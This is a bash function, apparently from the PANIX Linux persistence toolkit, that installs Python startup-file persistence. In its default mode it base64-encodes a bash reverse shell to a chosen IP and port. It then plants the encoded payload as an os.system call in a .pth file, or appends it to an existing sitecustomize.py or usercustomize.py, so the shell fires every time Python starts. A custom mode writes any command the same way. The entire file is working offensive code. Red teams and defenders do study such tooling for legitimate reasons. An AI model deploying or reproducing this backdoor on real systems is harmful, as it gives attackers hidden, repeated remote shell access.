setup_python_pth() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local mechanism=""
	local command=""
	local path=""

	if ! command -v python3 &>/dev/null; then
		echo "Error: 'python3' is not installed. Please install Python 3 to use this mechanism."
		exit 1
	fi

	usage_python_pth() {
		echo "Usage: ./panix.sh --python-pth [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default Python persistence settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --pth | --sitecustomize | --usercustomize  Specify the mechanism to use"
		echo "--custom                                Use custom Python persistence settings"
		echo "  --command <command>                     Specify custom file content"
		echo "  --path <path>                           Specify custom file path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--pth | --sitecustomize | --usercustomize )
				mechanism=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --pth"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --sitecustomize"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --usercustomize"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --python-pth --custom --command \"import os; os.system('whoami')\" --path \"/usr/lib/python3/dist-packages/panix.pth\""
				echo "./panix.sh --python-pth --custom --command \"import os; os.system('id')\" --path \"\$HOME/.local/lib/python3.11/site-packages/panix.pth\""
				exit 0
				;;
			--help|-h )
				usage_python_pth
				exit 0
				;;
			* )
				echo "Invalid option for --python-pth: $1"
				echo "Try './panix.sh --python-pth --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --pth, --sitecustomize, or --usercustomize."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Generate the base64-encoded reverse shell payload
		local payload
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &"
		local encoded_payload
		encoded_payload=$(echo -n "$payload" | base64 -w0)

		# Determine target directory for .pth files
		local target_dir=""

		if check_root; then
			# System-wide: find the first available site-packages or dist-packages directory
			local site_dirs
			site_dirs=$(python3 -c "import site; dirs = site.getsitepackages(); print('\n'.join(dirs))" 2>/dev/null)

			if [[ -z $site_dirs ]]; then
				echo "Error: Could not determine Python site-packages directories."
				exit 1
			fi

			# Pick the first directory that exists
			while IFS= read -r dir; do
				if [[ -d "$dir" ]]; then
					target_dir="$dir"
					break
				fi
			done <<< "$site_dirs"

			# If no existing directory was found, try to create the first one
			if [[ -z $target_dir ]]; then
				target_dir=$(echo "$site_dirs" | head -n1)
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		else
			# User-level: use user site-packages
			target_dir=$(python3 -m site --user-site 2>/dev/null)

			if [[ -z $target_dir ]]; then
				echo "Error: Could not determine Python user site-packages directory."
				exit 1
			fi

			# Create the directory if it doesn't exist
			if [[ ! -d "$target_dir" ]]; then
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		fi

		echo "[*] Target directory: $target_dir"

		case $mechanism in
		# Reference: https://dfir.ch/posts/publish_python_pth_extension/
		# Reference: https://www.volexity.com/blog/2024/04/12/zero-day-exploitation-of-unauthenticated-remote-code-execution-vulnerability-in-globalprotect-cve-2024-3400/
			--pth )
				local pth_file="${target_dir}/panix.pth"
				echo "import os; os.system('echo ${encoded_payload} | base64 -d | bash') # PANIX" > "$pth_file"
				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious .pth file created at: $pth_file"
				else
					echo "Error: Failed to create .pth file at $pth_file."
					exit 1
				fi
				;;
			--sitecustomize )
				# Python only imports sitecustomize.py once, from the first
				# location found in sys.path. On Debian/Ubuntu a system
				# sitecustomize.py often lives in /usr/lib/python3/dist-packages/.
				# If we create a second copy in a later path it is never loaded.
				# Therefore we must inject into the existing file (or create one
				# in the right location if none exists yet).
				local existing_sitecustomize
				existing_sitecustomize=$(python3 -c "import sitecustomize; print(sitecustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_sitecustomize" && -f "$existing_sitecustomize" ]]; then
					target_file="$existing_sitecustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing sitecustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing sitecustomize.py — create one in target_dir
					target_file="${target_dir}/sitecustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious sitecustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy sitecustomize.py at $target_file."
					exit 1
				fi
				;;
			--usercustomize )
				# Same logic as sitecustomize: inject into existing file if present.
				local existing_usercustomize
				existing_usercustomize=$(python3 -c "import usercustomize; print(usercustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_usercustomize" && -f "$existing_usercustomize" ]]; then
					target_file="$existing_usercustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing usercustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing usercustomize.py — create one in target_dir
					target_file="${target_dir}/usercustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious usercustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy usercustomize.py at $target_file."
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Create parent directory if it doesn't exist
		local parent_dir
		parent_dir=$(dirname "$path")
		if [[ ! -d "$parent_dir" ]]; then
			mkdir -p "$parent_dir"
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		echo "$command" > "$path"
		if [[ $? -eq 0 ]]; then
			echo "[+] Custom Python persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --python-pth."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	fi

	echo "[+] Python .pth persistence established!"
}
